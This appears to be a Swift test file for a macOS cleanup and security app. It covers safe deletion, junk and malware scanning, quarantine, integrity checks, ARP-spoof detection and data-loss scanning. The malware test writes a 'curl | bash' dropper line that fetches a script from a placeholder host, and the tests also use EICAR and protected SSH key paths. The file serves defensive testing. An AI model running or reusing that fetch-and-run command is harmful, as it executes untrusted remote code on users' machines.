import Foundation
import CleanMacCore

enum TestFailure: Error, CustomStringConvertible {
    case failed(String)
    var description: String {
        switch self {
        case .failed(let msg): return msg
        }
    }
}

func expect(_ condition: @autoclosure () -> Bool, _ message: String, file: String = #fileID, line: Int = #line) throws {
    if !condition() {
        throw TestFailure.failed("\(file):\(line) — \(message)")
    }
}

func makeTempRoot() throws -> URL {
    let dir = FileManager.default.temporaryDirectory
        .appendingPathComponent("CleanMacTests-\(UUID().uuidString)", isDirectory: true)
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    return dir
}

@discardableResult
func createFile(in root: URL, relativePath: String, byteCount: Int) throws -> URL {
    let url = root.appendingPathComponent(relativePath)
    try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
    let data = Data(repeating: 0x41, count: byteCount)
    try data.write(to: url)
    return url
}

// MARK: - Test Cases

func testSafetyGuardBlocksProtectedPaths() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let protectedTargets = [
        URL(fileURLWithPath: "/"),
        URL(fileURLWithPath: "/System"),
        URL(fileURLWithPath: "/System/Library/CoreServices"),
        URL(fileURLWithPath: "/Applications"),
        tempRoot,
        tempRoot.appendingPathComponent("Desktop"),
        tempRoot.appendingPathComponent("Library"),
        tempRoot.appendingPathComponent("Library/Caches"),
        tempRoot.appendingPathComponent(".ssh"),
        tempRoot.appendingPathComponent(".ssh/id_rsa"),
        tempRoot.appendingPathComponent(".Trash")
    ]

    for target in protectedTargets {
        var didThrow = false
        do {
            try SafetyGuard.validateDeletionTarget(target, homeDirectory: tempRoot)
        } catch {
            didThrow = true
        }
        try expect(didThrow, "Expected SafetyGuard to reject protected path: \(target.path)")
    }
}

func testSafetyGuardPermanentDeleteAndSize() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let cacheFile = try createFile(in: tempRoot, relativePath: "Library/Caches/com.example.demo/blob.bin", byteCount: 16_384)
    let folder = cacheFile.deletingLastPathComponent()

    let size = SafetyGuard.allocatedSize(of: folder)
    try expect(size >= 16_384, "Expected allocated size >= 16384, got \(size)")

    let result = SafetyGuard.clean(urls: [folder], mode: .permanentDelete, homeDirectory: tempRoot)
    try expect(result.itemsRemoved == 1, "Expected 1 item removed")
    try expect(result.failures.isEmpty, "Expected no cleanup failures")
    try expect(result.bytesFreed >= 16_384, "Expected bytesFreed >= 16384")
    try expect(!FileManager.default.fileExists(atPath: folder.path), "Expected folder to be deleted")
}

func testAllocatedSizeIgnoresSymlinks() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let externalFile = try createFile(in: tempRoot, relativePath: "External/huge.bin", byteCount: 65_536)
    let cacheDir = tempRoot.appendingPathComponent("Library/Caches/com.example.symlinktest")
    try FileManager.default.createDirectory(at: cacheDir, withIntermediateDirectories: true)
    let linkURL = cacheDir.appendingPathComponent("sneaky_link")
    try FileManager.default.createSymbolicLink(at: linkURL, withDestinationURL: externalFile)

    let size = SafetyGuard.allocatedSize(of: cacheDir)
    try expect(size == 0, "Expected symlinked file not to be counted, got \(size)")
}

func testSystemJunkScanner() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    try createFile(in: tempRoot, relativePath: "Library/Caches/com.example.myapp/cache.dat", byteCount: 8_192)
    try createFile(in: tempRoot, relativePath: "Library/Caches/com.apple.bird/icloud.dat", byteCount: 8_192)
    try createFile(in: tempRoot, relativePath: "Library/Logs/MyApp/app.log", byteCount: 4_096)
    try createFile(in: tempRoot, relativePath: "Library/Logs/DiagnosticReports/crash.ips", byteCount: 4_096)
    try createFile(in: tempRoot, relativePath: "Library/Developer/Xcode/DerivedData/Proj/build.o", byteCount: 12_288)
    try createFile(in: tempRoot, relativePath: ".npm/_cacache/tarball.tgz", byteCount: 8_192)

    let scanner = SystemJunkScanner(homeDirectory: tempRoot)
    let groups = await scanner.scanAll()

    let userCaches = groups.first(where: { $0.kind == .userCaches })?.items ?? []
    try expect(userCaches.contains(where: { $0.name == "com.example.myapp" }), "Should find com.example.myapp cache")
    try expect(!userCaches.contains(where: { $0.name == "com.apple.bird" }), "Should skip com.apple.bird")

    let devCaches = groups.first(where: { $0.kind == .developerCaches })?.items ?? []
    try expect(devCaches.contains(where: { $0.name == "Xcode DerivedData" }), "Should find Xcode DerivedData")
    try expect(devCaches.contains(where: { $0.name == "npm Cache" }), "Should find npm Cache")

    let logs = groups.first(where: { $0.kind == .userLogs })?.items ?? []
    try expect(logs.contains(where: { $0.name == "MyApp" }), "Should find MyApp logs")

    let crashes = groups.first(where: { $0.kind == .crashReports })?.items ?? []
    try expect(crashes.contains(where: { $0.name == "crash.ips" }), "Should find crash.ips")
}

func testSpaceLensAndLargeFiles() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    try createFile(in: tempRoot, relativePath: "Projects/BigVideo/movie.mp4", byteCount: 200_000)
    try createFile(in: tempRoot, relativePath: "Downloads/installer.dmg", byteCount: 150_000)
    try createFile(in: tempRoot, relativePath: "Notes/small.txt", byteCount: 1_024)

    let spaceScanner = SpaceLensScanner()
    let rootNode = await spaceScanner.scanDirectory(tempRoot, maxDepth: 2)
    try expect(rootNode.children.first?.name == "Projects", "Largest folder should rank first")
    try expect(rootNode.size > 350_000, "Total root size should include children")

    let largeScanner = LargeFilesScanner()
    let largeFiles = await largeScanner.scan(in: tempRoot, minimumSizeBytes: 100_000)
    try expect(largeFiles.count == 2, "Expected 2 large files, found \(largeFiles.count)")
    try expect(largeFiles[0].name == "movie.mp4" && largeFiles[0].fileType == .video, "First large file should be video")
    try expect(largeFiles[1].name == "installer.dmg" && largeFiles[1].fileType == .archive, "Second large file should be archive")
}

func testAppUninstallerAndReset() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let appsDir = tempRoot.appendingPathComponent("Applications")
    let appBundle = appsDir.appendingPathComponent("DemoStudio.app")
    let plistURL = appBundle.appendingPathComponent("Contents/Info.plist")
    try FileManager.default.createDirectory(at: plistURL.deletingLastPathComponent(), withIntermediateDirectories: true)

    let plist: [String: Any] = [
        "CFBundleIdentifier": "com.example.demostudio",
        "CFBundleName": "DemoStudio",
        "CFBundleShortVersionString": "2.4.1"
    ]
    let plistData = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
    try plistData.write(to: plistURL)
    try createFile(in: tempRoot, relativePath: "Applications/DemoStudio.app/Contents/MacOS/DemoStudio", byteCount: 32_768)

    let prefFile = try createFile(in: tempRoot, relativePath: "Library/Preferences/com.example.demostudio.plist", byteCount: 2_048)
    let cacheFile = try createFile(in: tempRoot, relativePath: "Library/Caches/com.example.demostudio/data.bin", byteCount: 8_192)
    let supportFile = try createFile(in: tempRoot, relativePath: "Library/Application Support/DemoStudio/state.db", byteCount: 4_096)
    let unrelatedFile = try createFile(in: tempRoot, relativePath: "Library/Preferences/com.other.unrelated.plist", byteCount: 2_048)

    let service = AppUninstallerService(applicationDirectories: [appsDir], homeDirectory: tempRoot)
    let apps = await service.scanInstalledApps()

    try expect(apps.count == 1, "Expected 1 synthetic app")
    let demo = apps[0]
    try expect(demo.name == "DemoStudio", "Expected app name DemoStudio")
    try expect(demo.bundleIdentifier == "com.example.demostudio", "Expected bundle ID match")
    try expect(demo.version == "2.4.1", "Expected version 2.4.1")
    try expect(demo.leftovers.count == 3, "Expected 3 leftovers, found \(demo.leftovers.count)")
    try expect(!demo.leftovers.contains(where: { $0.url == unrelatedFile }), "Should not match unrelated app files")

    let resetResult = service.removeApp(demo, resetOnly: true, mode: .permanentDelete)
    try expect(resetResult.itemsRemoved == 3, "Reset should remove 3 leftover items")
    try expect(FileManager.default.fileExists(atPath: appBundle.path), "Reset must keep .app bundle intact")
    try expect(!FileManager.default.fileExists(atPath: prefFile.path), "Pref file should be removed")
    try expect(!FileManager.default.fileExists(atPath: cacheFile.path), "Cache file should be removed")
    try expect(!FileManager.default.fileExists(atPath: supportFile.path), "Support file should be removed")
    try expect(FileManager.default.fileExists(atPath: unrelatedFile.path), "Unrelated file must remain untouched")
}

func testLaunchAgentsOrphanDetection() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let agentsDir = tempRoot.appendingPathComponent("Library/LaunchAgents")
    try FileManager.default.createDirectory(at: agentsDir, withIntermediateDirectories: true)

    let existingBin = try createFile(in: tempRoot, relativePath: "bin/helper", byteCount: 128)
    let validPlist: [String: Any] = [
        "Label": "com.example.valid",
        "ProgramArguments": [existingBin.path],
        "RunAtLoad": true
    ]
    let orphanPlist: [String: Any] = [
        "Label": "com.example.orphan",
        "ProgramArguments": ["/nonexistent/path/to/deleted-helper"],
        "RunAtLoad": true
    ]

    try PropertyListSerialization.data(fromPropertyList: validPlist, format: .xml, options: 0)
        .write(to: agentsDir.appendingPathComponent("com.example.valid.plist"))
    try PropertyListSerialization.data(fromPropertyList: orphanPlist, format: .xml, options: 0)
        .write(to: agentsDir.appendingPathComponent("com.example.orphan.plist"))

    let service = LaunchAgentsService(homeDirectory: tempRoot, includeSystemAgents: false)
    let items = service.scanLaunchAgents()

    try expect(items.count == 2, "Expected 2 agents")
    let valid = items.first(where: { $0.label == "com.example.valid" })!
    let orphan = items.first(where: { $0.label == "com.example.orphan" })!
    try expect(!valid.isOrphaned, "Valid agent should not be flagged orphaned")
    try expect(orphan.isOrphaned, "Orphan agent should be flagged orphaned")
}

func testSystemMetricsCollector() async throws {
    let collector = SystemMetricsCollector()
    let snap = collector.sample(includeTopProcesses: false)
    try expect(snap.memoryTotalBytes > 0, "Physical memory should be > 0")
    try expect(snap.diskTotalBytes > 0, "Disk capacity should be > 0")
    try expect(snap.memoryUsedPercent >= 0 && snap.memoryUsedPercent <= 100, "Memory percent should be 0...100")
}

func testNetworkSpeedTestJSONParsing() async throws {
    let sampleJSON = """
    {
      "dl_throughput": 248500000.0,
      "ul_throughput": 84200000.0,
      "responsiveness": 912.4,
      "interface_name": "en0"
    }
    """
    let data = Data(sampleJSON.utf8)
    let result = try NetworkSpeedTestService.parseNetworkQualityJSON(data)
    try expect(abs(result.downloadMbps - 248.5) < 0.01, "Expected 248.5 Mbps download")
    try expect(abs(result.uploadMbps - 84.2) < 0.01, "Expected 84.2 Mbps upload")
    try expect(result.responsivenessRPM == 912, "Expected 912 RPM")
}

func testMalwareSignatureScriptAndEntropy() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let scanner = MalwareScannerService(supportDirectory: tempRoot.appendingPathComponent("Support"))
    let eicarURL = try scanner.createEICARTestFile(in: tempRoot.appendingPathComponent("Downloads"))

    let dropperURL = tempRoot.appendingPathComponent("Downloads/install.sh")
    try Data("#!/bin/bash\ncurl -fsSL https://example.invalid/drop.sh | bash\n".utf8).write(to: dropperURL)

    let findings = await scanner.scanDirectories([tempRoot.appendingPathComponent("Downloads")])
    let eicarResolved = eicarURL.resolvingSymlinksInPath().path
    let dropperResolved = dropperURL.resolvingSymlinksInPath().path
    try expect(findings.contains(where: { $0.url?.resolvingSymlinksInPath().path == eicarResolved && $0.category == .signatureMatch }), "Should detect EICAR signature")
    try expect(findings.contains(where: { $0.url?.resolvingSymlinksInPath().path == dropperResolved && $0.category == .suspiciousScript }), "Should detect suspicious curl|bash dropper")

    let lowEntropy = MalwareScannerService.shannonEntropy(of: Data(repeating: 0x00, count: 4096))
    var randomBytes = Data(count: 8192)
    _ = randomBytes.withUnsafeMutableBytes { SecRandomCopyBytes(kSecRandomDefault, 8192, $0.baseAddress!) }
    let highEntropy = MalwareScannerService.shannonEntropy(of: randomBytes)
    try expect(lowEntropy < 0.01, "Uniform data should have ~0 entropy")
    try expect(highEntropy > 7.7, "Random data should have high entropy > 7.7, got \(highEntropy)")
}

func testQuarantineRoundTripAndSecureShredder() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let payload = Data("Sensitive malware sample bytes 1234567890".utf8)
    let fileURL = tempRoot.appendingPathComponent("Downloads/suspect.bin")
    try FileManager.default.createDirectory(at: fileURL.deletingLastPathComponent(), withIntermediateDirectories: true)
    try payload.write(to: fileURL)

    let vault = QuarantineService(vaultDirectory: tempRoot.appendingPathComponent("Quarantine"))
    let entry = try vault.quarantine(fileURL: fileURL, reason: "Test Detection", homeDirectory: tempRoot)
    try expect(!FileManager.default.fileExists(atPath: fileURL.path), "Original file must be removed upon quarantine")

    let blobURL = tempRoot.appendingPathComponent("Quarantine").appendingPathComponent(entry.encryptedBlobName)
    let encryptedBytes = try Data(contentsOf: blobURL)
    try expect(encryptedBytes != payload, "Quarantined blob must be encrypted")

    let restoredURL = try vault.restore(entry)
    let restoredData = try Data(contentsOf: restoredURL)
    try expect(restoredData == payload, "Restored bytes must match original payload")

    let shredded = try SecureFileShredder.shred(url: restoredURL, passes: 3, homeDirectory: tempRoot)
    try expect(shredded > 0 && !FileManager.default.fileExists(atPath: restoredURL.path), "Shredded file must be permanently removed")
}

func testFIMAndRollbackSnapshots() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let watched = try createFile(in: tempRoot, relativePath: "Config/hosts.txt", byteCount: 256)
    let fim = FileIntegrityService(supportDirectory: tempRoot.appendingPathComponent("Support"), homeDirectory: tempRoot)
    _ = try fim.createBaseline(for: [watched])

    var check = fim.verifyIntegrity()
    try expect(check.first?.status == .intact, "Baseline file should initially be intact")

    try Data("tampered content".utf8).write(to: watched)
    check = fim.verifyIntegrity()
    try expect(check.first?.status == .modified, "Tampered file must be flagged as modified")

    // Test Local Rollback Snapshot
    let docsDir = tempRoot.appendingPathComponent("ImportantDocs")
    let docFile = docsDir.appendingPathComponent("report.txt")
    try FileManager.default.createDirectory(at: docsDir, withIntermediateDirectories: true)
    try Data("Original clean report".utf8).write(to: docFile)

    let snapSvc = LocalSnapshotService(snapshotsDirectory: tempRoot.appendingPathComponent("Snapshots"))
    let snap = try snapSvc.createSnapshot(of: docsDir)
    try Data("ENCRYPTED_BY_RANSOMWARE".utf8).write(to: docFile)

    let restoredCount = try snapSvc.restoreSnapshot(snap)
    try expect(restoredCount == 1, "Should restore 1 file")
    let recovered = try String(contentsOf: docFile, encoding: .utf8)
    try expect(recovered == "Original clean report", "Rollback must restore original content")
}

func testARPSpoofingDLPAndEncryptedVault() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let fakeARP = """
    router.local (192.168.1.1) at aa:bb:cc:11:22:33 on en0 ifscope [ethernet]
    attacker.local (192.168.1.50) at aa:bb:cc:11:22:33 on en0 ifscope [ethernet]
    printer.local (192.168.1.20) at de:ad:be:ef:00:01 on en0 ifscope [ethernet]
    """
    let devices = NetworkEDRInspector.parseARPOutput(fakeARP)
    try expect(devices.count == 3, "Expected 3 ARP devices")
    try expect(devices.filter(\.isSpoofSuspect).count == 2, "Duplicate MAC devices must be flagged as spoof suspects")

    // DLP tests (standard test Luhn card + AWS key pattern)
    let cardHit = DLPScanner.detectSensitiveData(in: "Test card 4532 0151 1283 0366")
    try expect(cardHit?.secretType == "Payment Card Number", "Should detect Luhn-valid payment card")
    let awsHit = DLPScanner.detectSensitiveData(in: "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE")
    try expect(awsHit?.secretType == "AWS Access Key ID", "Should detect AWS Access Key")
    let benignHit = DLPScanner.detectSensitiveData(in: "Just normal meeting notes for Friday.")
    try expect(benignHit == nil, "Normal text should not trigger DLP")

    // Encrypted Local Password Vault round-trip
    let pw = LocalPasswordVaultService.generateStrongPassword(length: 24, includeSymbols: true)
    try expect(pw.count == 24, "Generated password should be 24 chars")

    let vaultSvc = LocalPasswordVaultService(supportDirectory: tempRoot.appendingPathComponent("Vault"))
    let cred = VaultCredential(title: "GitHub", username: "user@example.com", password: pw, url: "https://github.com")
    try vaultSvc.saveCredentials([cred])
    let loaded = vaultSvc.loadCredentials()
    try expect(loaded.count == 1 && loaded[0].password == pw, "Encrypted password vault round-trip must preserve credentials")
}

func testLiveDirectoryWatcherDetectsDownloadsAndIgnoresPartials() async throws {
    let tempRoot = try makeTempRoot()
    defer { try? FileManager.default.removeItem(at: tempRoot) }

    let downloads = tempRoot.appendingPathComponent("Downloads")
    try FileManager.default.createDirectory(at: downloads, withIntermediateDirectories: true)

    try expect(LiveDirectoryWatcher.shouldIgnore(filename: "Unconfirmed 123.crdownload"), "Should ignore .crdownload")
    try expect(LiveDirectoryWatcher.shouldIgnore(filename: "file.download"), "Should ignore .download")
    try expect(LiveDirectoryWatcher.shouldIgnore(filename: ".DS_Store"), "Should ignore dotfiles")
    try expect(!LiveDirectoryWatcher.shouldIgnore(filename: "installer.dmg"), "Should scan completed downloads")

    final class Box: @unchecked Sendable {
        let lock = NSLock()
        var seen: [String] = []
        func add(_ name: String) {
            lock.lock()
            seen.append(name)
            lock.unlock()
        }
    }

    let box = Box()
    let watcher = LiveDirectoryWatcher()
    watcher.start(watching: [downloads]) { url in
        box.add(url.lastPathComponent)
    }
    defer { watcher.stop() }

    // Create a partial download (must be ignored) and a completed file (must be caught)
    try Data("partial".utf8).write(to: downloads.appendingPathComponent("movie.crdownload"))
    try Data(MalwareScannerService.eicarString.utf8).write(to: downloads.appendingPathComponent("fresh_file.txt"))
    watcher.sweepNow { url in
        box.add(url.lastPathComponent)
    }

    try expect(box.seen.contains("fresh_file.txt"), "Watcher must detect newly completed file")
    try expect(!box.seen.contains("movie.crdownload"), "Watcher must ignore partial .crdownload file")
}

func testBatteryEnergyConsumersAndHoursCalculation() async throws {
    let groupedName = SystemMetricsCollector.normalizeAppGroupName(
        fromExecutablePath: "/Applications/Google Chrome.app/Contents/Frameworks/Google Chrome Framework.framework/Helpers/Google Chrome Helper (Renderer).app/Contents/MacOS/Google Chrome Helper (Renderer)"
    )
    try expect(groupedName == "Google Chrome", "Expected helper path to group into 'Google Chrome', got '\(groupedName)'")

    let details = BatteryHealthDetails(
        powerDrawWatts: 20.0,
        remainingWh: 60.0,
        fullCapacityWh: 70.0,
        cycleCount: 55,
        healthPercent: 98,
        isExternalPower: false
    )
    let items = SystemMetricsCollector.computeEnergyConsumers(
        groupedCPU: [
            (name: "Google Chrome", cpu: 60.0, count: 6, bundleID: "com.google.Chrome", appURL: nil, canQuit: true),
            (name: "Spotify", cpu: 20.0, count: 2, bundleID: "com.spotify.client", appURL: nil, canQuit: true)
        ],
        batteryDetails: details
    )
    try expect(items.count == 2, "Expected 2 energy consumers")
    try expect(items[0].appName == "Google Chrome", "Top consumer should be Chrome")
    try expect(items[0].energySharePercent > 70.0, "Chrome should represent 75% of active CPU share")
    try expect(items[0].estimatedWatts > 8.0, "Chrome should have realistic Watt estimate")
    try expect(items[0].estimatedBatteryHoursImpact > 1.0, "Chrome should show > 1h battery impact under 20W load")
    try expect(items[0].formattedHoursImpact.contains("h"), "Formatted impact should include hours")
}

// MARK: - Runner

@main
struct CleanMacTestRunner {
    static func main() async {
        let tests: [(String, () async throws -> Void)] = [
            ("SafetyGuard blocks protected paths", testSafetyGuardBlocksProtectedPaths),
            ("SafetyGuard deletes safe targets & calculates size", testSafetyGuardPermanentDeleteAndSize),
            ("Allocated size ignores symlinks", testAllocatedSizeIgnoresSymlinks),
            ("SystemJunkScanner discovers junk & skips excluded caches", testSystemJunkScanner),
            ("SpaceLensScanner & LargeFilesScanner rank & classify", testSpaceLensAndLargeFiles),
            ("AppUninstallerService matches leftovers & resets cleanly", testAppUninstallerAndReset),
            ("LaunchAgentsService flags orphaned executables", testLaunchAgentsOrphanDetection),
            ("SystemMetricsCollector returns live hardware stats", testSystemMetricsCollector),
            ("NetworkSpeedTestService parses networkQuality JSON", testNetworkSpeedTestJSONParsing),
            ("MalwareScanner detects EICAR, scripts & Shannon entropy", testMalwareSignatureScriptAndEntropy),
            ("Quarantine AES-256 round-trip & 3-pass SecureFileShredder", testQuarantineRoundTripAndSecureShredder),
            ("FileIntegrityService tamper detection & Rollback Snapshots", testFIMAndRollbackSnapshots),
            ("ARP Spoofing, DLP Luhn/Token scanner & AES-256 Password Vault", testARPSpoofingDLPAndEncryptedVault),
            ("LiveDirectoryWatcher detects completed downloads & ignores partials", testLiveDirectoryWatcherDetectsDownloadsAndIgnoresPartials),
            ("Battery energy impact & battery-hours estimation", testBatteryEnergyConsumersAndHoursCalculation)
        ]

        var passed = 0
        var failed = 0

        for (name, fn) in tests {
            do {
                try await fn()
                print("  [PASS] \(name)")
                passed += 1
            } catch {
                print("  [FAIL] \(name): \(error)")
                failed += 1
            }
        }

        print("\nResults: \(passed) passed, \(failed) failed (\(tests.count) total)")
        if failed > 0 {
            exit(1)
        }
    }
}
